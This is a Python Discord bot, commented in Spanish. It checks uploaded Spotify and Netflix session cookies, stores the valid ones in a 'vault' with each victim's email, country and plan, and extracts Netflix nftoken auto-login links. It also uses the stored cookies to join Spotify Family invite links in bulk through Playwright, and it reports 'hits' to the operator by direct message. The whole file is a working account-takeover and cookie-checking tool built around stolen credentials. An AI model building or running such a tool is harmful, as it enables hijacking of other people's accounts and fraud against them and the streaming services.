import os, re, json, time, sqlite3, asyncio, logging, traceback
from pathlib import Path
import httpx
import discord
from discord import app_commands
from discord.ext import commands
from playwright.async_api import async_playwright

# --- Checker real de Spotify (maneja el handshake TOTP actual) ---
try:
    from spotapi import AsyncClient as SpotifyClient, LoginExpired
    SPOTAPI_OK = True
except ImportError:
    SPOTAPI_OK = False
    log.warning("spotapi no instalado; validación de Spotify deshabilitada")

# ---------------------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------------------
TOKEN = os.getenv("DISCORD_TOKEN", "").strip()
HIT_USER_ID = int(os.getenv("HIT_USER_ID", "0") or "0")
PROXY = os.getenv("SPOTIFY_PROXY", "").strip()
CONCURRENCY = max(1, int(os.getenv("SPOTIFY_CONCURRENCY", "2") or "2"))
SPOTIFY_DOMAIN = ".spotify.com"
DB = Path("/app/data/vault.db")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("sp-bot")

# ---------------------------------------------------------------------------
# BASE DE DATOS (añade columna 'service')
# ---------------------------------------------------------------------------
def db():
    DB.parent.mkdir(parents=True, exist_ok=True)
    c = sqlite3.connect(DB, timeout=10)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    with db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS cookies(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            service TEXT DEFAULT 'spotify',
            name TEXT, cookies_json TEXT, account_email TEXT,
            account_country TEXT, account_product TEXT,
            status TEXT DEFAULT 'unused', joined_url TEXT,
            joined_at REAL, created_at REAL)""")
        cols = [r[1] for r in c.execute("PRAGMA table_info(cookies)").fetchall()]
        if "service" not in cols:
            c.execute("ALTER TABLE cookies ADD COLUMN service TEXT DEFAULT 'spotify'")
        c.commit()

def add_cookie(service, name, cookies, email=None, country=None, product=None):
    with db() as c:
        cur = c.execute(
            "INSERT INTO cookies(service,name,cookies_json,account_email,account_country,account_product,created_at) "
            "VALUES(?,?,?,?,?,?,?)",
            (service, name, json.dumps(cookies), email, country, product, time.time()))
        cid = cur.lastrowid; c.commit()
    return cid

def list_cookies():
    with db() as c:
        rows = c.execute("""SELECT id,service,name,account_email,account_country,account_product,
                            status,joined_url,joined_at FROM cookies ORDER BY id""").fetchall()
    return [dict(r) for r in rows]

def get_cookie(cid):
    with db() as c:
        row = c.execute("SELECT * FROM cookies WHERE id=?", (cid,)).fetchone()
    return dict(row) if row else None

def available_cookies(service="spotify"):
    with db() as c:
        rows = c.execute("SELECT id,name,cookies_json FROM cookies WHERE status='unused' AND service=? ORDER BY id", (service,)).fetchall()
    return [{"id": r["id"], "name": r["name"], "cookies": json.loads(r["cookies_json"])} for r in rows]

def update_account_info(cid, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (email, country, product, cid))
        c.commit()

def mark_joined(cid, url, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET status='joined',joined_url=?,joined_at=?,
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (url, time.time(), email, country, product, cid))
        c.commit()

def mark_invalid(cid):
    with db() as c:
        c.execute("UPDATE cookies SET status='invalid' WHERE id=?", (cid,)); c.commit()

def clean_invalid():
    with db() as c:
        n = c.execute("DELETE FROM cookies WHERE status='invalid'").rowcount
        c.commit()
    return n

def delete_all_cookies():
    with db() as c:
        n = c.execute("DELETE FROM cookies").rowcount
        c.commit()
    return n

def save_hit(cid, link, status, plan, account, detail):
    with db() as c:
        c.execute("INSERT INTO hits(cookie_id,link,status,plan,account,detail,ts) VALUES(?,?,?,?,?,?,?)",
                  (cid, link, status, plan, account, detail, time.time())); c.commit()

# ---------------------------------------------------------------------------
# PARSER DE COOKIES (soporta #HttpOnly_, Netscape, JSON, blob)
# ---------------------------------------------------------------------------
def parse_cookies(text: str) -> dict:
    text = (text or "").strip()
    if not text: return {}
    if text.startswith("[") or text.startswith("{"):
        try:
            data = json.loads(text)
            if isinstance(data, list):
                return {c["name"]: c["value"] for c in data if isinstance(c, dict) and "name" in c and "value" in c}
            if isinstance(data, dict):
                return {str(k): str(v) for k, v in data.items()}
        except: pass
    if "\t" in text:
        out = {}
        for raw_line in text.splitlines():
            line = raw_line.rstrip("\r\n")
            if not line.strip(): continue
            if line.startswith("#HttpOnly_"): line = line[len("#HttpOnly_"):]
            elif line.startswith("#"): continue
            p = line.split("\t")
            if len(p) >= 7:
                name, value = p[5].strip(), p[6].strip()
                if name: out[name] = value
        if out: return out
    out = {}
    for pair in re.split(r"[;\n]", text):
        if "=" in pair:
            k, v = pair.strip().split("=", 1)
            if k and v: out[k.strip()] = v.strip()
    return out

def parse_multi_cookies(text: str) -> list[dict]:
    text = (text or "").strip()
    if not text: return []
    blocks = re.split(r"\n\s*(?:={3,}|-{3,}|\*{3,})\s*\n|\n\s*\n+", text)
    result = []
    for b in blocks:
        b = b.strip()
        if not b: continue
        c = parse_cookies(b)
        if c: result.append(c)
    if len(result) <= 1 and text.count("sp_dc") > 1:
        parts = re.split(r"(?=sp_dc\s*=)", text)
        alt = []
        for p in parts:
            if "sp_dc" not in p: continue
            c = parse_cookies(p)
            if c: alt.append(c)
        if alt: result = alt
    return result

# ---------------------------------------------------------------------------
# VALIDACIÓN SPOTIFY (con spotapi — handshake TOTP actualizado)
# ---------------------------------------------------------------------------
async def validate_spotify(cookies: dict):
    if not SPOTAPI_OK:
        log.warning("spotapi no disponible; usando fallback básico")
        # Fallback: intentar get_access_token clásico (puede fallar en 2026)
        sp_dc = cookies.get("sp_dc")
        if not sp_dc: return False, None
        h = {"User-Agent": UA, "Cookie": f"sp_dc={sp_dc}"}
        try:
            async with httpx.AsyncClient(timeout=20, proxy=PROXY or None) as c:
                r = await c.get("https://open.spotify.com/get_access_token?reason=transport&productType=web_player", headers=h)
                if r.status_code != 200: return False, None
                data = r.json()
                if data.get("isAnonymous"): return False, None
                return True, {"email": "", "country": "", "product": ""}
        except: return False, None

    cookie_str = "; ".join(f"{k}={v}" for k, v in cookies.items())
    try:
        client = await SpotifyClient.from_cookies(cookie_str)
        async with client:
            resp = await client.get("https://api.spotify.com/v1/me", authorized=True)
            if resp.status_code != 200:
                return False, None
            me = resp.json()
            return True, {
                "email": me.get("email"),
                "country": me.get("country"),
                "product": me.get("product"),
                "display_name": me.get("display_name"),
                "id": me.get("id"),
            }
    except LoginExpired:
        return False, None
    except Exception as e:
        log.warning(f"spotapi validate error: {e}")
        return False, None

# ---------------------------------------------------------------------------
# VALIDACIÓN NETFLIX (lógica de harshitkamboj/Netflix-Cookie-Checker v4.6)
# ---------------------------------------------------------------------------
async def validate_netflix(cookies: dict):
    s = httpx.AsyncClient(timeout=25, headers={"User-Agent": UA})
    for k, v in cookies.items():
        s.cookies.set(k, v, domain=".netflix.com")
    try:
        r = await s.get("https://www.netflix.com/account", follow_redirects=True)
        if r.status_code != 200 or "sign in" in r.text.lower()[:3000]:
            return False, None
        plan = ""
        m = re.search(r'"currentPlan":"([^"]+)"', r.text) or re.search(r'"planName":"([^"]+)"', r.text)
        if m: plan = m.group(1)
        email = ""
        em = re.search(r'"email":"([^"]+)"', r.text)
        if em: email = em.group(1)
        token = None
        tm = re.search(r'nftoken[=:"]+([A-Za-z0-9_\-]{20,})', r.text)
        if tm: token = tm.group(1)
        links = {}
        if token:
            links = {
                "TV": f"https://netflix.com/tv2?nftoken={token}",
                "PC": f"https://netflix.com/?nftoken={token}",
                "Mobile": f"https://netflix.com/unsupported?nftoken={token}",
            }
        return True, {"email": email, "plan": plan, "links": links, "country": ""}
    except Exception as e:
        log.warning(f"Netflix validate error: {e}")
        return False, None
    finally:
        await s.aclose()

# ---------------------------------------------------------------------------
# CHECKER DE JOIN SPOTIFY FAMILY (Playwright — necesario para el join)
# ---------------------------------------------------------------------------
async def check_spotify_link(browser, cookies: dict, url: str, address: str | None = None):
    out = {"status": "unknown", "detail": "", "plan": "Family",
           "account": None, "country": None, "product": None}
    ok, info = await validate_spotify(cookies)
    if not ok:
        out["status"] = "invalid_cookie"
        out["detail"] = "sp_dc inválido o expirado"
        return out
    out["account"] = info.get("email")
    out["country"] = info.get("country")
    out["product"] = info.get("product")

    ctx = await browser.new_context(user_agent=UA, locale="en-US")
    try:
        await ctx.add_cookies([
            {"name": n, "value": v, "domain": SPOTIFY_DOMAIN, "path": "/", "secure": True}
            for n, v in cookies.items()
        ])
        page = await ctx.new_page()
        await page.goto(url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(3000)

        if "/login" in page.url or "/signup" in page.url:
            out["status"] = "invalid_cookie"; out["detail"] = "Redirigido a login"
            return out

        body = (await page.locator("body").inner_text()).lower()
        for pat, st, det in [
            ("family plan you tried to join is full", "full", "Plan lleno"),
            ("plan is full", "full", "Plan lleno"),
            ("lleno", "full", "Plan lleno"),
            ("invalid link", "expired", "Link expirado"),
            ("expired", "expired", "Link expirado"),
            ("already a member", "already_member", "Ya es miembro"),
            ("ya eres miembro", "already_member", "Ya es miembro"),
        ]:
            if pat in body:
                out["status"] = st; out["detail"] = det; return out

        accept = None
        for sel in [
            "button:has-text('Accept invite')", "button:has-text('Aceptar invitación')",
            "a:has-text('Accept invite')", "a:has-text('Aceptar invitación')",
            "button:has-text('Accept')", "button:has-text('Aceptar')",
        ]:
            loc = page.locator(sel).first
            if await loc.count() > 0: accept = loc; break

        if accept is None:
            out["status"] = "needs_address"; out["detail"] = "Pide dirección"; return out

        await accept.click(timeout=10000)
        await page.wait_for_timeout(5000)
        body = (await page.locator("body").inner_text()).lower()

        addr_input = page.locator(
            "input[name='address'], input[placeholder*='address' i], input[placeholder*='dirección' i]"
        ).first
        if await addr_input.count() > 0 and address:
            await addr_input.fill(address)
            submit = page.locator("button[type='submit'], button:has-text('Confirm'), button:has-text('Confirmar')").first
            if await submit.count() > 0:
                await submit.click()
                await page.wait_for_timeout(4500)
                body = (await page.locator("body").inner_text()).lower()

        for pat, st, det in [
            ("welcome to family", "joined", "Unido al plan Familiar"),
            ("you're in", "joined", "Unido al plan Familiar"),
            ("joined", "joined", "Unido al plan Familiar"),
            ("bienvenido", "joined", "Unido al plan Familiar"),
            ("full", "full", "Plan lleno"),
            ("lleno", "full", "Plan lleno"),
            ("expired", "expired", "Link expirado"),
            ("already", "already_member", "Ya es miembro"),
            ("confirm your address", "needs_address", "Pide dirección"),
        ]:
            if pat in body:
                out["status"] = st; out["detail"] = det; return out

        out["detail"] = "Resultado no reconocido"
        return out
    except Exception as e:
        out["status"] = "error"; out["detail"] = str(e); return out
    finally:
        await ctx.close()

# ---------------------------------------------------------------------------
# DISCORD BOT
# ---------------------------------------------------------------------------
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)
tree = bot.tree
_pw = None; _browser = None; _lock = asyncio.Lock(); _sem = asyncio.Semaphore(CONCURRENCY)

async def get_browser():
    global _pw, _browser
    async with _lock:
        if _browser: return _browser
        _pw = await async_playwright().start()
        _browser = await _pw.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"])
        return _browser

STATUS_EMOJI = {"joined": "🎉", "full": "❌", "expired": "⏰", "invalid_cookie": "🚫",
                "needs_address": "⚠️", "already_member": "ℹ️", "unknown": "❓", "error": "💥"}
STATUS_COLOR = {"joined": 0x1DB954, "full": 0xF87171, "expired": 0xFBBF24,
                "invalid_cookie": 0x9CA3AF, "needs_address": 0xF97316,
                "already_member": 0x60A5FA, "unknown": 0x6B7280, "error": 0xDC2626}

def build_embed(cid, name, link, r, service="spotify"):
    st = r.get("status", "unknown")
    emoji = STATUS_EMOJI.get(st, "❓")
    title = f"{emoji} {'Netflix' if service=='netflix' else 'Spotify Family'} — {st.upper()}"
    embed = discord.Embed(title=title, description=r.get("detail", ""), color=STATUS_COLOR.get(st, 0x6B7280))
    embed.add_field(name="Cookie", value=f"#{cid} `{name}`", inline=True)
    if r.get("account"): embed.add_field(name="Cuenta", value=r["account"], inline=True)
    if r.get("plan"): embed.add_field(name="Plan", value=r["plan"], inline=True)
    if r.get("country"): embed.add_field(name="País", value=r["country"], inline=True)
    if r.get("product"): embed.add_field(name="Producto", value=r["product"], inline=True)
    if link: embed.add_field(name="Invitación", value=f"```{link[:180]}```", inline=False)
    for k, v in (r.get("links") or {}).items():
        embed.add_field(name=k, value=f"```{v}```", inline=False)
    return embed

async def send_dm(channel, user, embed):
    try:
        await user.send(embed=embed)
        return
    except: pass
    if HIT_USER_ID:
        try:
            u = await bot.fetch_user(HIT_USER_ID); await u.send(embed=embed); return
        except: pass
    if channel:
        try: await channel.send(embed=embed)
        except: pass

# ---------------------------------------------------------------------------
# PROCESADORES DE ARCHIVOS
# ---------------------------------------------------------------------------
pending_upload = {}  # user_id -> (tipo, user, replace)

async def process_cookies_file(channel, raw, user, replace=False):
    if replace:
        delete_all_cookies()
    blocks = parse_multi_cookies(raw)
    if not blocks:
        await send_dm(channel, user, discord.Embed(description="❌ No hay cookies válidas en el archivo.", color=0xF87171))
        return
    added, invalid, lines = 0, 0, []
    for i, cookies in enumerate(blocks, 1):
        # Detectar servicio
        if "sp_dc" in cookies:
            service = "spotify"
            ok, info = await validate_spotify(cookies)
        elif "NetflixId" in cookies or "SecureNetflixId" in cookies:
            service = "netflix"
            ok, info = await validate_netflix(cookies)
        else:
            invalid += 1; lines.append(f"❌ Bloque #{i} — servicio no reconocido"); continue
        if ok:
            name = f"{service}_{i}_{(info.get('country') or '??')}"
            cid = add_cookie(service, name, cookies, email=info.get("email"),
                             country=info.get("country"), product=info.get("product"))
            added += 1
            lines.append(f"✅ `#{cid}` **{name}** ({service}) · 📧 `{info.get('email')}` · 🌍 `{info.get('country')}`")
        else:
            invalid += 1; lines.append(f"❌ Bloque #{i} ({service}) — cookie inválida")
    embed = discord.Embed(title=f"📦 Cookies procesadas — {added} válidas / {invalid} inválidas",
                          description="\n".join(lines[:25]), color=0x1DB954 if added else 0xF87171)
    await send_dm(channel, user, embed)

async def process_links_file(channel, raw, user):
    cookies = available_cookies("spotify")
    if not cookies:
        await send_dm(channel, user, discord.Embed(description="❌ No hay cookies de Spotify disponibles.", color=0xF87171))
        return
    entries, link, addr = [], None, None
    for line in raw.splitlines():
        line = line.strip()
        if not line: continue
        m = re.search(r"https://www\.spotify\.com/family/join/invite/[A-Za-z0-9]+/?", line)
        if m:
            if link: entries.append((link, addr))
            link, addr = m.group(0), None
        elif "Address:" in line:
            addr = line.split("Address:", 1)[1].strip()
            if addr.lower() in ("not found", "n/a", "unknown", ""): addr = None
    if link: entries.append((link, addr))
    if not entries:
        await send_dm(channel, user, discord.Embed(description="❌ No se encontraron links de Spotify Family.", color=0xF87171))
        return

    browser = await get_browser()
    available = list(cookies)
    joined, summary = 0, []
    for idx, (url, add) in enumerate(entries, 1):
        if not available:
            summary.append(f"⚠️ Se acabaron las cookies en #{idx}"); break
        for c in list(available):
            async with _sem:
                r = await check_spotify_link(browser, c["cookies"], url, address=add)
            st = r["status"]
            if st == "joined":
                mark_joined(c["id"], url, r.get("account"), r.get("country"), r.get("product"))
                save_hit(c["id"], url, "joined", "Family", r.get("account"), r.get("detail"))
                await send_dm(channel, user, build_embed(c["id"], c["name"], url, r, "spotify"))
                available.remove(c); joined += 1
                summary.append(f"🎉 #{idx} unida por `{c['name']}`")
                break
            elif st in ("full", "expired", "already_member", "needs_address"):
                summary.append(f"{STATUS_EMOJI.get(st,'')} #{idx} {st}"); break
            elif st == "invalid_cookie":
                mark_invalid(c["id"]); available.remove(c); continue
    embed = discord.Embed(title=f"🎵 Chequeo completo — {joined}/{len(entries)} unidas",
                          description="\n".join(summary[:25]), color=0x1DB954 if joined else 0x6B7280)
    await send_dm(channel, user, embed)

# ---------------------------------------------------------------------------
# PANEL
# ---------------------------------------------------------------------------
class PanelView(discord.ui.View):
    def __init__(self): super().__init__(timeout=None)

    @discord.ui.button(label="📥 Subir Cookies TXT", style=discord.ButtonStyle.success, custom_id="panel_upload")
    async def btn_upload(self, interaction: discord.Interaction, button: discord.ui.Button):
        pending_upload[interaction.user.id] = ("cookies", interaction.user, False)
        await interaction.response.send_message(
            "📥 **Envía ahora el archivo `.txt` o `.json` con las cookies** (Spotify o Netflix).\n"
            "El bot detecta el servicio automáticamente. Tu mensaje será borrado.", ephemeral=True)

    @discord.ui.button(label="📥 Subir Cookies (REEMPLAZAR)", style=discord.ButtonStyle.danger, custom_id="panel_replace", row=1)
    async def btn_replace(self, interaction: discord.Interaction, button: discord.ui.Button):
        pending_upload[interaction.user.id] = ("cookies", interaction.user, True)
        await interaction.response.send_message(
            "⚠️ **Esto BORRA todas las cookies actuales** y luego importa las del TXT.\nEnvía el archivo.", ephemeral=True)

    @discord.ui.button(label="📄 Subir Links Spotify TXT", style=discord.ButtonStyle.primary, custom_id="panel_links")
    async def btn_links(self, interaction: discord.Interaction, button: discord.ui.Button):
        pending_upload[interaction.user.id] = ("links", interaction.user, False)
        await interaction.response.send_message(
            "📄 **Envía el archivo `.txt` con links de Spotify Family** (`Link:` + `Address:`).", ephemeral=True)

    @discord.ui.button(label="📋 Ver Vault", style=discord.ButtonStyle.secondary, custom_id="panel_vault")
    async def btn_vault(self, interaction: discord.Interaction, button: discord.ui.Button):
        items = list_cookies()
        lines = []
        for c in items:
            emoji = {"unused": "🟢", "joined": "🎉", "invalid": "❌"}.get(c["status"], "⚪")
            lines.append(f"{emoji} `#{c['id']}` **{c['name']}** ({c['service']}) — {c['status']} · `{c.get('account_email','')}`")
        embed = discord.Embed(title=f"🗂️ Vault ({len(items)})",
                              description="\n".join(lines[:40]) or "Vacío",
                              color=0x1DB954)
        await interaction.response.send_message(embed=embed, ephemeral=True)

    @discord.ui.button(label="🧹 Limpiar Inválidas", style=discord.ButtonStyle.danger, custom_id="panel_clean")
    async def btn_clean(self, interaction: discord.Interaction, button: discord.ui.Button):
        n = clean_invalid()
        await interaction.response.send_message(f"🧹 {n} cookies inválidas eliminadas.", ephemeral=True)

def panel_embed():
    return discord.Embed(title="🎵 Panel de Cookies (Spotify + Netflix)",
                         description=(
                             "**📥 Subir Cookies TXT** — autodetecta Spotify o Netflix\n"
                             "**📥 Subir Cookies (REEMPLAZAR)** — borra todo y luego importa\n"
                             "**📄 Subir Links Spotify TXT** — chequea links Family\n"
                             "**📋 Ver Vault** — lista de cookies\n"
                             "**🧹 Limpiar Inválidas** — borra cookies muertas\n\n"
                             "🔑 **Spotify** se valida con `spotapi` (handshake TOTP actual).\n"
                             "🎬 **Netflix** se valida con la lógica de `harshitkamboj`.\n"
                             "📬 Los hits van a tu DM."),
                         color=0x1DB954)

@tree.command(name="panel", description="Abre el panel de botones")
async def panel_cmd(interaction: discord.Interaction):
    await interaction.response.send_message(embed=panel_embed(), view=PanelView())

# ---------------------------------------------------------------------------
# EVENTOS
# ---------------------------------------------------------------------------
@bot.event
async def on_ready():
    init_db()
    await tree.sync()
    bot.add_view(PanelView())
    log.info(f"✅ Bot listo como {bot.user}")

@bot.event
async def on_message(message: discord.Message):
    if message.author.bot: return
    if message.author.id in pending_upload and message.attachments:
        tipo, user, replace = pending_upload.pop(message.author.id)
        att = message.attachments[0]
        if not att.filename.lower().endswith((".txt", ".json")):
            await message.channel.send("❌ Solo acepto `.txt` o `.json`."); return
        raw = (await att.read()).decode("utf-8", errors="ignore")
        try: await message.delete()
        except discord.Forbidden: log.warning("Sin permiso para borrar mensaje")
        except Exception: pass
        if tipo == "cookies":
            asyncio.create_task(process_cookies_file(message.channel, raw, user, replace))
        else:
            asyncio.create_task(process_links_file(message.channel, raw, user))
        return
    await bot.process_commands(message)

if __name__ == "__main__":
    if not TOKEN:
        log.critical("DISCORD_TOKEN vacío")
    else:
        bot.run(TOKEN, log_handler=None)
